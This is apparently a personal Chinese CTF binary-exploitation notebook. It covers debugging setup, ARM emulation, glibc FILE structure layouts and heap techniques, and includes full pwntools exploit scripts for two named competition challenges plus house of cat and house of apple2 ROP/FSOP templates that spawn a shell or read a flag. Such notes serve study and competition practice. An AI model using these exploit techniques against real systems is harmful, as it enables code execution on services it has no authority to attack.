# docker 动调

gdbserver指令

```shell
gdbserver :port filename
gdbserver :port --attach pid
```



dockerfile 里先提前暴露好gdbserver要公开的端口，然后用下面指令

```c
docker run -d -p 题目port:题目port -p target_port:target_port --cap-add=SYS_PTRACE <image_name>
```



```
```





# gadget 寻找

```
1、ropper --file ./libc.so.6 --nocolor > g1
2、ROPgadget --binary ./libc.so.6> g2
```

然后对应寄存器去搜，这样比用指令去搜简单





# 异架构

## arm

### ①调试

可以用process从而可以用脚本启动程序，除去-g port，其他的可以修改为题目自带的run.sh脚本

```python
io=process(["qemu-arm","-L","./","-g",port,filename])
```



要用gdb-multiarch启动gdb，并且修改~/.gdbinit的内容为：

```shell
#source ~/peda/peda.py
source ~/CTFtools/pwndbg/gdbinit.py
#source ~/CTFtools/gef/gef/gef.py
#source ~/CTFtools/Pwngdb/pwngdb.py
#source ~/CTFtools/Pwngdb/angelheap/gdbinit.py


set auto-load safe-path /
define hook-run
python
import angelheap
angelheap.init_angelheap()
end
end
source ~/.d2d.py
```

当使用 gdb-multiarch 调试时，会出现地址无法显示内容的情况，这个时候可以用 `vmmap-explore address` 来显示地址内容

如果是没开启 pie 的程序，则可以直接使用 `vmmap-load filename` 来显示地址内容



### ②指令集

`pop {r0, pc}`等同于 `pop rdi ; ret`



### ③例题：湾区杯2025 signal

```python
from pwn import *
context(os='linux',arch='arm',log_level='debug')

filename = './cli_patched'

ifremote=0
if ifremote==1:
    io=remote('node5.buuoj.cn',26743)
else:
    io=process(["qemu-arm","-L","./","-g","9998",filename])#



elf = ELF(filename)
#libc = elf.libc
libc=ELF("./lib/libc.so.6")
def dbg():
    gdb.attach(io)
    pause()

s = lambda x : io.send(x)
sl = lambda x : io.sendline(x)
sa = lambda x , y : io.sendafter(x , y)
sla = lambda x , y : io.sendlineafter(x , y)
r = lambda x : io.recv(x)
ru = lambda x : io.recvuntil(x)
rl = lambda x : io.recvline()
inter = lambda : io.interactive()

#dbg()

cot =process(["nc","-lvvp","9999"])

# cot.sendline(b'3 5')

# pause()
# cot.sendline(b'1 4')
# ru(b'signal')
# cot.sendline(b'1 5')





pause()
ru(b'------------------------------')
cot.sendline(b'3 5')

sleep(1)

sla(b'target: ',b'1')
sla(b' record it!\n',b'a'*0x33)


ru(b'a'*0x33)
canary= u32(r(4))-0xa
log.info("canary:"+hex(canary))

#pause()



sla(b'target: ',b'2')

ru(b'waiting 1s...')
cot.sendline(b'1 4')

# ru(b'need to wait for a while\n')
# pause()
cot.sendline(b'1 5')
sla(b'you need to walk: ',b'65534')



pop_r3_pc = 0x4000088C 
mov_r0_r3_pop_r11_pc = 0x40001228
puts_addr = 0x4000153C
payload = b'a'*0x30+p32(canary)+p32(0)*3+p32(pop_r3_pc)+p32(0x40012f80)+p32(mov_r0_r3_pop_r11_pc)+p32(0)+p32(0x40001020)
sla(b'registration information:\n',payload)

libc_addr = u32(r(4))-libc.sym['puts']
log.info("libc_addr:"+hex(libc_addr))

system_addr = libc_addr+libc.sym['system']
binsh_addr = libc_addr+libc.search(b"/bin/sh\x00").__next__() 
log.info("puts_offset:"+hex(libc.sym['puts']))
log.info("system_addr:"+hex(system_addr))
log.info("binsh_addr:"+hex(binsh_addr))

pop_r0_pc = libc_addr+0x00122800
pause()


ru(b'waiting 1s...')
cot.sendline(b'1 4')

sla(b'you need to walk: ',b'65534')

payload = b'a'*0x30+p32(canary)+p32(0)*3+p32(pop_r0_pc)+p32(binsh_addr)+p32(system_addr)
sla(b'registration information:\n',payload)

inter()
```









# heap



## IO结构体

### _IO_FILE_plus

```python
from pwn import *

class File_x64:
    def __init__(self):
        control1 = p32(0)
        self.flags_32 = p32(0)
        self.readptr = p64(0)
        self.readend = p64(0)#1
        self.readbase = p64(0)
        self.writebase = p64(0)
        self.writeptr = p64(0)
        self.writeend = p64(0)
        self.bufbase = p64(0)
        self.bufend = p64(0)
        self.savebase = p64(0)
        self.backupbase = p64(0)
        self.saveend = p64(0)
        self.markets = p64(0)
        self.chain = p64(0)
        self.fileno_32 = p32(0)
        self.flags2_32 = p32(0)
        self.oldoffset = p64(0)
        self.oldcolumn_16 = p16(0)
        self.vtableoffset_8 = p8(0)
        self.shortbuf_8 = p8(0)
        control2 = p32(0)
        self.lock = p64(0)
        self.offset = p64(0)
        self.codecvt = p64(0)
        self.widedata = p64(0)
        self.freereslist = p64(0)
        self.freeresbuf = p64(0)
        self.pad5 = p64(0)
        self.mode_32 = p32(0)
        unused = p32(0) * 5
        self.vtable = p64(0)

class File_x64:
    def __init__(self):
        self.readptr = p64(0)
        self.readend = p64(0)
        self.readbase = p64(0)
        self.writebase = p64(0)
        self.writeptr = p64(0)
        self.writeend = p64(0)
        self.bufbase = p64(0)
        self.bufend = p64(0)
        self.savebase = p64(0)
        self.backupbase = p64(0)
        self.saveend = p64(0) #58

        self.iostate_count = p32(0)
        self.iostate_value_wch = p32(0)

        self.iolaststate_count = p32(0)
        self.iolaststate_value_wch = p32(0) #68

        self.cdin_step = p64(0)
        self.cdin_outbuf = p64(0)
        self.cdin_outbufend = p64(0)
        self.cdin_flags = p32(0)
        self.cdin_invocationcounter = p32(0)
        self.cdin_interneluse = p32(0)
        control1= p32(0)
        self.cdin_statep = p64(0)
        self.cdin_count = p32(0)
        self.cdin_value_wch = p32(0) #100

        self.cdout_step = p64(0)
        self.cdout_outbuf = p64(0)
        self.cdout_outbufend = p64(0)
        self.cdout_flags = p32(0)
        self.cdout_invocationcounter = p32(0)
        self.cdout_interneluse = p32(0)
        control1= p32(0)
        self.cdout_statep = p64(0)
        self.cdout_count = p32(0)
        self.cdout_value_wch = p32(0) #138

        self.shortbuf = p32(0)
        control2 = p32(0)
        self.vtable = p64(0)

```



### _IO_wide_data

```python
{
  _IO_read_ptr = 0x0,
  _IO_read_end = 0x0,
  _IO_read_base = 0x0,
  _IO_write_base = 0x0,
  _IO_write_ptr = 0x0,
  _IO_write_end = 0x0,
  _IO_buf_base = 0x0,
  _IO_buf_end = 0x0,
  _IO_save_base = 0x0,
  _IO_backup_base = 0x0,
  _IO_save_end = 0x0,
  _IO_state = {
    __count = 0,
    __value = {
      __wch = 0,
      __wchb = "\000\000\000"
    }
  },
  _IO_last_state = {
    __count = 0,
    __value = {
      __wch = 0,
      __wchb = "\000\000\000"
    }
  },
  _codecvt = {
    __cd_in = {
      step = 0x0,
      step_data = {
        __outbuf = 0x0,
        __outbufend = 0x0,
        __flags = 0,
        __invocation_counter = 0,
        __internal_use = 0,
        __statep = 0x0,
        __state = {
          __count = 0,
          __value = {
            __wch = 0,
            __wchb = "\000\000\000"
          }
        }
      }
    },
    __cd_out = {
      step = 0x0,
      step_data = {
        __outbuf = 0x0,
        __outbufend = 0x0,
        __flags = 0,
        __invocation_counter = 0,
        __internal_use = 0,
        __statep = 0x0,
        __state = {
          __count = 0,
          __value = {
            __wch = 0,
            __wchb = "\000\000\000"
          }
        }
      }
    }
  },
  _shortbuf = L"",
  _wide_vtable = 0x7bbf616170c0 <_IO_wfile_jumps>
}
```





### _wide_vtable

```python
 
    _wide_vtable #每个都是8字节
   {
  __dummy = 0,
  __dummy2 = 0,
  __finish = 0x7bbf6148bff0 <_IO_new_file_finish>,
  __overflow = 0x7bbf61486390 <__GI__IO_wfile_overflow>,
  __underflow = 0x7bbf61484fd0 <__GI__IO_wfile_underflow>,
  __uflow = 0x7bbf61483840 <__GI__IO_wdefault_uflow>,
  __pbackfail = 0x7bbf61483600 <__GI__IO_wdefault_pbackfail>,
  __xsputn = 0x7bbf61486840 <__GI__IO_wfile_xsputn>,
  __xsgetn = 0x7bbf6148b2b0 <__GI__IO_file_xsgetn>,
  __seekoff = 0x7bbf61485750 <__GI__IO_wfile_seekoff>,
  __seekpos = 0x7bbf6148e4b0 <_IO_default_seekpos>,
  __setbuf = 0x7bbf6148a5a0 <_IO_new_file_setbuf>,
  __sync = 0x7bbf614866a0 <__GI__IO_wfile_sync>,
  __doallocate = 0x7bbf6147fe90 <_IO_wfile_doallocate>,
  __read = 0x7bbf6148b930 <__GI__IO_file_read>,
  __write = 0x7bbf6148aec0 <_IO_new_file_write>,
  __seek = 0x7bbf6148a670 <__GI__IO_file_seek>,
  __close = 0x7bbf6148a590 <__GI__IO_file_close>,
  __stat = 0x7bbf6148aeb0 <__GI__IO_file_stat>,
  __showmanyc = 0x7bbf6148f420 <_IO_default_showmanyc>,
  __imbue = 0x7bbf6148f430 <_IO_default_imbue>
}

0x0  : __dummy
0x8  : __dummy2
0x10 : __finish
0x18 : __overflow
0x20 : __underflow
0x28 : __uflow
0x30 : __pbackfail
0x38 : __xsputn
0x40 ：__xsgetn
0x48 : __seekoff
0x50 : __seekpos
0x58 : __setbuf
0x60 : __sync
0x68 : __doallocate
0x70 : __read
0x78 : __write
0x80 : __seek
0x88 : __close
0x90 : __stat
0x98 : __showmanyc
0xa0 : __imbue
```





### 查看IO结构体

```shell
p *(struct _IO_FILE_plus *)
p *(struct _IO_wide_data *)
p *(const struct _IO_jump_t *)
```







## libc_got

### ①printf

```c
printf->__vfprintf_internal->buffered_vfprintf->__vfprintf_internal->__strchrnul_avx2
```



### ②puts

```c
puts->__strlen_avx2
```





## tcachebin attack

### mp结构体



### house of botcake

当程序中存在 `uaf` 但是无edit时，用这个方法来构造 `double free` 

先，，此时。

1. 申请 10 个堆块
2. 让前面七个 `chunk`进入 `tcache bin` （0-6)
3. 先 free 掉 chunk8，再 free 掉 chunk7，让chunk 7，8合并
4. 再申请一个堆块，留出一个 `tcache bin` 的位置
5. free 掉 chunk8

此时chunk 8 既属于 `unsorted bin` 也属于 `tcache bin`

```python
for i in range(10):
    add(i,0xf0,b'a'*8)


for i in range(7):
    free(i)

free(8)
free(7)

add(11,0xf0,b'a'*8)

free(8)
```







## largebin attack

largebin的最小大小为0x410

```python
malloc(0,0x428) #chunk0
malloc(1,0x20)
malloc(2,0x418) #chunk1
malloc(3,0x20)

free(0)
malloc(0x438)
#此时chunk0进入largebin

free(2)
#此时chunk1进入unsortedbin

payload = p64(chunk0->fd)+p64(chunk0->bk)+p64(chunk0->fd_nextsize)+p64(target_addr - 0x20)
edit(0,payload)

malloc(0x438)
#此时就能将chunk1的地址写入target
```





## off-by-null

### 1-有heap的地址

当拥有heap地址之后就能去伪造堆块实现unlink

只需要申请三个堆块，前两个申请成小堆，第一个用来作伪造堆块的头部，在第一个堆块的0x8的地址写上sizeof(chunk1+chunk2-0x10)，然后将伪造的chunk的fd写上 ((chunk2内容的地址)-0x18) ,将伪造的chunk的bk写上 ((chunk2内容的地址)-0x10)。在chunk2写入指向伪造的chunk的地址，并在chunk2的末尾也就是chunk3的presize 写入伪造的堆块的大小

#### 例题-湾区杯2025 digital_bomb：

```python
#!/usr/bin/env python

'''
    author: GeekCmore
    time: 2025-09-08 14:01:24
'''
from pwn import *

context(os = "linux", arch = "amd64", log_level = "debug")
filename = "digtal_bomb_patched"
libcname = "/home/a1te/.config/cpwn/pkgs/2.35-0ubuntu3.10/amd64/libc6_2.35-0ubuntu3.10_amd64/lib/x86_64-linux-gnu/libc.so.6"
host = "pwn-1a8be56848.challenge.xctf.org.cn"
port = 9999
elf = context.binary = ELF(filename)
if libcname:
    libc = ELF(libcname)
gs = '''
b main
set debug-file-directory /home/a1te/.config/cpwn/pkgs/2.35-0ubuntu3.10/amd64/libc6-dbg_2.35-0ubuntu3.10_amd64/usr/lib/debug


decompiler  connect ida --host 127.0.0.1 --port 3662
'''

def start():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript = gs)
    elif args.REMOTE:
        return remote(host, port,ssl=True)
    else:
        return process(elf.path)

io = start()

def dbg():
    gdb.attach(io)
    pause()

s = lambda x : io.send(x)
sl = lambda x : io.sendline(x)
sa = lambda x , y : io.sendafter(x , y)
sla = lambda x , y : io.sendlineafter(x , y)
r = lambda x : io.recv(x)
ru = lambda x : io.recvuntil(x)
rl = lambda x : io.recvline(x)
inter = lambda : io.interactive()

#dbg()

def openbomb():
    sla(b"Enter min (0-500): ",b'0')
    sla(b"Enter max (0-500): ",b'1')
    sla(b'Your guess :',b'1')

def cmd(idx):
    sla(b'Your choice >>',str(idx).encode())

def new_message(idx,size,content):
    cmd(1)
    sla(b'Index >> \n',str(idx))
    sla(b'Size >> \n',str(size).encode())
    s(content)

def delete_message(idx):
    cmd(2)
    sla(b'Index >> \n',str(idx).encode())

def show_message(idx):
    cmd(3)
    sla(b'Index >> \n',str(idx).encode())

def edit_message(idx,content):
    cmd(666)
    sa(b'Index >> \n',str(idx).encode())
    s(content)

openbomb()

new_message(0,0x600,b'a')
new_message(1,0x100,b'a')
delete_message(0)
new_message(0,0x800,b'a')
new_message(2,0x600,b'a')
edit_message(2,b'a'*0x11)

cmd(3)
show_message(2)
ru(b'a'*0x10)
heap_addr = u64(r(6).ljust(8,b'\x00'))-0x290
log.success('heap_addr: ' + hex(heap_addr))


new_message(3,0x60,b'a')
new_message(4,0x60,b'a')

new_message(5,0x4f8,b'a')

delete_message(3)

payload=p64(0)+p64(0xd1)+p64(heap_addr+0x1240-0x18)+p64(heap_addr+0x1240-0x10)
new_message(3,0x60,payload)

delete_message(4)
payload = p64(heap_addr+0x11d0)+b'a'*0x58+p64(0xd0)
new_message(4,0x68,payload)
pause()
new_message(6,0x20,b'a')

delete_message(5)

new_message(7,0x50,b'a')
show_message(4)

ru(b'4:\n')
libc_addr = u64(r(6).ljust(8,b'\x00'))-0x21ace0
log.success('libc_addr: ' + hex(libc_addr))

new_message(5,0x68,b'a')

new_message(8,0x4f0,b'a')

delete_message(3)
payload=p64(0)+p64(0xd1)+p64(heap_addr+0x1240-0x18)+p64(heap_addr+0x1240-0x10)
new_message(3,0x60,payload)

delete_message(4)
payload = p64(heap_addr+0x11d0)+b'a'*0x58+p64(0xd0)
new_message(4,0x68,payload)


delete_message(8)

new_message(8,0x78,b'a')
delete_message(4)

#new_message(4,0x68,b'a')

delete_message(0)
new_message(0,0x48,b'1')
new_message(9,0x48,b'2')
new_message(10,0x48,b'3')

delete_message(10)
delete_message(9)
delete_message(0)

libc_got = libc_addr +0x21a098

payload = p64(0)*3+p64(0x51)+p64(((heap_addr+0x1260)>>12)^(libc_got-0x18))*2

new_message(0,0x60,payload)
new_message(4,0x40,b'a'*0x10)
pause()


#__strlen_avx2
payload = p64(libc_addr + 0x1a10c0)+p64(libc_addr + 0x280f0)+p64(libc_addr +0x19f040)+p64(libc_addr+0xebc85)
new_message(9,0x40,payload+b'\n')
io.interactive()
```





### 2-当无法泄露heap地址时

1、申请空间

```python
create(0x410)#0 A
create(0x100)#1 #padding
create(0x430)#2 B
create(0x430)#3 C
create(0x100)#4 padding
create(0x480)#5 H
create(0x420)#6 D
create(0x100)#7 padding
```

![img](E:\PWN\pwn.assets\9d5d6b7a53a4b5fcdf948f033429c891.jpeg)



绿色为填充块，第一个填充为了C能申请到‘00’的位置，第二个为隔断关键块之后unlink的时候用，第三个防止top_chunk融合

黄色为辅助块，为了能够篡改下面的chunk_fd或chunk_size做准备

红色为unlink块，最后unlink的时候是关键，fd、bk关键位置需要和最开始的效果图一样

注意：申请块的时候没有定死，需要最关键的chunk_C预留在’00’位置即可

2、保留chunk_C的fd、bk指针
在off_by_null中释放在申请的时候会因为’\x00’截断导致指针残留无效，这个时候就需要用的辅助块，申请大于辅助块的chunk这样就能在原来chunk上残留完整数据，并且可以利用**’假溢出‘**完成对’原位置的chunk篡改‘

依次释放A、C、D，这个时候效果和最开始效果一致，但是保留指针没这么简单

![img](E:\PWN\pwn.assets\f8d08d30b9034a39236c1df8d19a8bd5.png)

这一步需要保留chunk_C的指针，用上chunk_C的辅助块，释放chunk_B，申请比chunk_B大的chunk，大多少自己随意(但是不能太大)，只要保留old_C的fd、bk即可,我这里申请（chunk_B+0x20），并且篡改old_C_size为（chunk_C+padding）–0x550

![img](E:\PWN\pwn.assets\bf88a6e5b4206ac51d037d8418123b24.png)

```python
free(0)
free(3)
free(6)
free(2)
payload=b'\x00'*0x430+p64(0)+p32(0x551)
create(0x450,payload)#0 B1
create(0x410)#2 #c1
create(0x410)#3  A
create(0x420)#6 D

```

![img](E:\PWN\pwn.assets\a67f472a366631eb3ff3f58ce44865a7.png)

最总效果就是old_c的大小被篡改为0x551并且保留了fd，bk指向

最后把外面的chunk全部申请回来。

3、保留chunk_A的bk指针
因为申请chunk的时候，chunk_A、chunk_D会掉入lagrbins中，所以还需要再次给chunk_A的bk位置附上old_C，但是old_C的指针已经被释放，无法直接使用old_C,但是可以利用new_C(后面重新拿回的chunk_c部分)，因为两个地址相差不大，并且old_c位于’00‘处，刚好利用最后’\x00‘的截断完成对chunk_A的bk完成篡改

释放chunk_A、new_C,这个时候A_bk指向old_c+0x20(0x55555555bc20)

![在这里插入图片描述](E:\PWN\pwn.assets\490249f02839110d0299d371030221ba.png)

```python
free(3)
free(2)
create(0x410,b'\x00'*8)#2    A
```

把chunk_A申请回来的时候利用off_by_null篡改bk最后一字节就行

![在这里插入图片描述](E:\PWN\pwn.assets\399d5831ab5f1f878f335237675d1f5b.png)

这个时候A,C都完成unlink部分，最后需要D即可完成最终unlink

3、保留chunk_D的fd指针
保留fd指针不会像bk那样，所以需要使用到辅助块，具体造作步骤和保留chunk_C指针一样，利用’假溢出’即可

释放chunk_D

```python
free(6)
free(5)# x/20gx 0x55555555c5e0
create(0x4f8,b'a'*0x480+p64(0)+p64(0x431))#3 #H # x /20gx 0x55555555c5e0
create(0x3c0-0x8)#5 new_D
create(0x418)#6 new_c
```



![在这里插入图片描述](E:\PWN\pwn.assets\b98220fd49fae67a4bb6f499b64a6bf2.png)


这个时候chunk_D的fd已经有残留，再释放辅助块H

![在这里插入图片描述](E:\PWN\pwn.assets\960877435a05d9aeba6f6b5b54e2080b.png)

和chunk_C保留一样，申请大于辅助块的chunk，然后对chunk_D造成’假溢出‘，篡改fd指针最后一字节即可

![在这里插入图片描述](E:\PWN\pwn.assets\93d61700c2d73fb3b2cc50584e0eef53.png)


最后将外面的chunk全回收

4、off_by_null完成unlink融合
这个时候的chunk_C已经被我们篡改了size，0x551(原C+填充区域)，那么之后在对chunk_H造成off_by_null抹除pre_inuse并在pre_size填上0x550,因为之前我们篡改了chunk_C的大小使其刚好到H为0x550。

利用chunk_H上的一个填充块即可

```python
free(4)
create(0x108,b'\x00'*0x100+p64(0x550))#4
free(3)
```


![在这里插入图片描述](E:\PWN\pwn.assets\11097c413337a5f97eb5c07cc47be764.png)

![](E:\PWN\pwn.assets\19da2e190985208271264612870073ea.png)


释放chunk_H完成unlink，融合了0xa51大小的chunk，之后就是正常的堆上操作

![释放chunk_H完成unlink，融合了0xa51大小的chunk，之后就是正常的堆上操作](E:\PWN\pwn.assets\d5af8e770d943be016f7adece0caeca8.png)







## house of cat

E:\PWN\glibc\house_of_cat\demo

板子

```python
orw = flat([pop_rdi,0,close_addr])
orw += flat([pop_rdi,ropchain_addr,pop_rsi,0,pop_rdx_r12,0,0,pop_rax,2,syscall])
orw += flat([pop_rdi,0,pop_rsi,fake_IO_addr,pop_rdx_r12,0x50,0,read_addr])
orw += flat([pop_rdi,1,write_addr])

ropchain = b'flag\x00\x00\x00\x00'
ropchain += p64(0)
ropchain += p64(0)
ropchain += p64(setcontext_addr + 61)
ropchain = ropchain.ljust(0xa0,b'\x00')
ropchain += p64(ropchain_addr + 0xb0)
ropchain += p64(retn)
ropchain += orw

wide_data = p64(0)
wide_data += p64(0) 
wide_data += p64(0) 
wide_data += p64(0)
wide_data += p64(ropchain_addr)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(0)
wide_data += p64(ropchain_addr)

fake_IO_FILE = p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0) 
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(heap_base + 0x600)  # _lock = writable address = 0
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(fake_IO_addr + 224) # widedata
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(0)
fake_IO_FILE += p64(libc_base + 0x2160d0)  # vtable= IO_wfile_jumps + 0x10
fake_IO_FILE += wide_data

fake_IO_addr = heap_leak
ropchain_addr = heap_base + 0x13b0
stderr_addr = libc_base + libc.sym['stderr']
setcontext_addr = libc_base + libc.sym['setcontext']
pop_rax = libc_base + 0x45eb0
pop_rdi = libc_base + 0x2a3e5
pop_rsi = libc_base + 0x2be51
pop_rdx_r12 = libc_base + 0x11f497
syscall = libc_base + 0x91396
retn = pop_rdi + 1
open_addr = libc_base + libc.sym['open']
read_addr = libc_base + libc.sym['read']
write_addr = libc_base + libc.sym['write']
close_addr = libc_base + libc.sym['close']
```





## house of apple2

IO结构体布局

```python
0x0:'_flags',
0x8:'_IO_read_ptr',
0x10:'_IO_read_end',
0x18:'_IO_read_base',
0x20:'_IO_write_base',
0x28:'_IO_write_ptr',
0x30:'_IO_write_end',
0x38:'_IO_buf_base',
0x40:'_IO_buf_end',
0x48:'_IO_save_base',
0x50:'_IO_backup_base',
0x58:'_IO_save_end',
0x60:'_markers',
0x68:'_chain',
0x70:'_fileno',
0x74:'_flags2',
0x78:'_old_offset',
0x80:'_cur_column',
0x82:'_vtable_offset',
0x83:'_shortbuf',
0x88:'_lock',
0x90:'_offset',
0x98:'_codecvt',
0xa0:'_wide_data',
0xa8:'_freeres_list',
0xb0:'_freeres_buf',
0xb8:'__pad5',
0xc0:'_mode',
0xc4:'_unused2',
0xd8:'vtable'
```



### ① 调用链

```
exit
    __run_exit_handlers
        _IO_cleanup
            _IO_flush_all_lockp
                _IO_wfile_overflow ((_IO_FILE_plus->vtable)+0x18)
                    _IO_wdoallocbuf
                        _IO_WDOALLOCATE
                            *(fp->_wide_data->_wide_vtable + 0x68)(fp)
```

程序在虚表中的调用采用的是宏调用。当调用vtable里的函数指针时，程序会用 `IO_validate_vtable` 函数来检查vtable的地址是否在它设定好的区间内。如果我们需要通过修改 vtable 来劫持执行流的话，我们所控制的地址基本不可能满足这个条件。

以_IO_file_overflow调用为例

```
#define _IO_OVERFLOW(FP, CH) JUMP1 (__overflow, FP, CH)
 
#define JUMP1(FUNC, THIS, X1) (_IO_JUMPS_FUNC(THIS)->FUNC) (THIS, X1)
 
# define _IO_JUMPS_FUNC(THIS) (IO_validate_vtable (_IO_JUMPS_FILE_plus (THIS)))
```



但是在`_wide_vtable`虚表中的函数，同样也是使用宏调用，此时依旧是 `vtable->_overflow` 为例（此时的vtable地址和上面不同）:

```shell
#define _IO_WOVERFLOW(FP, CH) WJUMP1 (__overflow, FP, CH)
 
#define WJUMP1(FUNC, THIS, X1) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1)
 
#define _IO_WIDE_JUMPS_FUNC(THIS) _IO_WIDE_JUMPS(THIS)
 
#define _IO_WIDE_JUMPS(THIS) \
  _IO_CAST_FIELD_ACCESS ((THIS), struct _IO_FILE, _wide_data)->_wide_vtable
```

此时不会对 `_wide_vtable` 的地址进行合法性检查

因此可以通过劫持 `IO_FILE` 的 vtable 为 `_IO_wfile_jumps`，控制 `_wide_data`为可控的堆地址空间，从而控制 `_wide_vtable` 为可控的堆地址空间。控制程序执行流去执行 `_IO_Wxxxxx` 的函数，也就是 `_wide_vtable` 的函数



### ② 利用思路

#### 利用_IO_wfile_overflow函数控制程序执行流

对 `fp` 的设置如下：

- `_flags` 设置为 `~(2 | 0x8 | 0x800)`，这个不用太在意，如果不需要控制rdi的话，设置为0就行。如果要获得shell的话，需要设置为 `  sh;`，sh前面有两个空格
- `vtable` 设置为 `_IO_wfile_jumps/_IO_wfile_jumps_mmap/_IO_wfile_jumps_maybe_mmap` 地址，要注意控制偏移，让程序能成功调用 `_IO_wfile_overflow`
- `_wide_data` 设置为可控堆地址 `A` ，也就是要满足 `*(fp + 0xa0) = A`
- `_wide_data->_IO_write_base` 设置 0 ，也就是要满足 `*(A + 0x18) = 0`
- `_wide_data->_IO_buf_base` 设置 0 ，也就是要满足 `*(A+0x30) = 0`
- `_wide_data->_wide_vtable` 设置为可控堆地址 `B`，`*(A + 0xe0) = B`
- `_wide_data->_wide_vtable->doallocate` 将该地址设置为可控堆地址 `C` ，也就是 `*(B + 0x68) = C`





#### 利用puts劫持执行流

puts会调用 `_IO_2_1_stdout_->vtable->_IO_file_xsputn` ，在高板本需要 `_IO_2_1_stdout_->_lock` 可写，其他的检测和 `house of apple` 的检测一样，但是这里是 `call [fp->vtable + 0x38]`，所以需要将对应的去加减偏移，如果是调用 `_IO_file_overflow`，只需要将 `vtable = _IO_wfile_jumps-0x20`



**板子**

```python
fake_vtable_addr = libc_addr+libc.sym['_IO_wfile_jumps'] -0x20
writeadble_addr = heap_addr+0xb50
wide_data_addr = heap_addr + 0xba0
ropchain_addr = heap_addr + 0xca0
orw_addr = ropchain_addr+0x70

read_addr = libc_addr + libc.sym['read']
write_addr = libc_addr + libc.sym['write']
close_addr = libc_addr + libc.sym['close']
setcontext_addr = libc_addr + libc.sym['setcontext']
pop_rdi = libc_addr + 0x000000000002a3e5

pop_rsi = libc_addr + 0x000000000002be51

pop_rdx_r12 = libc_addr + 0x000000000011f2e7
pop_rax = libc_addr +0x0000000000045eb0
syscall = libc_addr + 0x0000000000091316
retn = libc_addr + 0x00000000000f7493

orw = flat([pop_rdi,0,close_addr])
orw += flat([pop_rdi,ropchain_addr,pop_rsi,0,pop_rdx_r12,0,0,pop_rax,2,syscall])
orw += flat([pop_rdi,0,pop_rsi,writeadble_addr,pop_rdx_r12,0x50,0,read_addr])
orw += flat([pop_rdi,1,write_addr])



ropchain = b'flag\x00\x00\x00\x00'
ropchain += p64(0)
ropchain += p64(0)
ropchain = ropchain.ljust(0x68,b'\x00')
ropchain += p64(setcontext_addr + 61)
ropchain += orw



IO_FILE_plus = p64(0)               #_flags         
IO_FILE_plus += p64(0)              #_IO_read_ptr
IO_FILE_plus += p64(0)              #_IO_read_end
IO_FILE_plus += p64(0)              #_IO_read_base
IO_FILE_plus += p64(0)              #_IO_write_base
IO_FILE_plus += p64(1)              #_IO_write_ptr
IO_FILE_plus += p64(0)              #_IO_write_end
IO_FILE_plus += p64(0)              #_IO_buf_base
IO_FILE_plus += p64(0)              #_IO_buf_end
IO_FILE_plus += p64(0)              #_IO_save_base
IO_FILE_plus += p64(0)              #_IO_backup_base
IO_FILE_plus += p64(0)              #_IO_save_end
IO_FILE_plus += p64(0)              #_markers
IO_FILE_plus += p64(0)              #_chain
IO_FILE_plus += p64(0)              #_fileno 无 _flags2
IO_FILE_plus += p64(0)              #_old_offset
IO_FILE_plus += p32(0)              #_cur_column
IO_FILE_plus += p32(0)              #_vtable_offset + _shortbuf
IO_FILE_plus += p64(writeadble_addr)              #_lock
IO_FILE_plus += p64(0)              #_offset
IO_FILE_plus += p64(0)              #_codecvt
IO_FILE_plus += p64(wide_data_addr)              #_wide_data
IO_FILE_plus += p64(0)              #_freeres_list
IO_FILE_plus += p64(0)              #_freeres_buf
IO_FILE_plus += p64(0)              #__pad5
IO_FILE_plus += p64(0)              #_mode
IO_FILE_plus += p64(0) + p64(0)             #_unused2
IO_FILE_plus += p64(fake_vtable_addr)              #vtable

wide_data = p64(0)                  #_IO_read_ptr
wide_data += p64(0)                 #_IO_read_end
wide_data += p64(0)                 #_IO_read_base
wide_data += p64(0)                 #_IO_write_base
wide_data += p64(0)                 #_IO_write_ptr
wide_data += p64(0)                 #_IO_write_end
wide_data += p64(0)                 #_IO_buf_base
wide_data += p64(0)                 #_IO_buf_end
wide_data += p64(0)                 #_IO_save_base
wide_data += p64(0)                 #_IO_backup_base
wide_data += p64(0)                 #_IO_save_end
wide_data += p64(0)                 #_IO_state.__count
wide_data += p64(0)                 #_IO_last_state.__count
wide_data += p64(0)                 #_codecvt.__cd_in.step
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__outbuf
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__outbufend
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__flags
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__internal_use
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__statep
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__state.__count
wide_data += p64(orw_addr)                 #_codecvt.__cd_out.step
wide_data += p64(retn)                 #_codecvt.__cd_out.step_data.__outbuf
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__outbufend
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__flags
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__internal_use
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__statep
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__state.__count
wide_data += p64(0)                 #_shortbuf
wide_data += p64(ropchain_addr)                 #_wide_vtable

#IO_FILE_plus += ropchain

wide_data = wide_data.ljust(0x100,b'\x00')
wide_data += ropchain

```





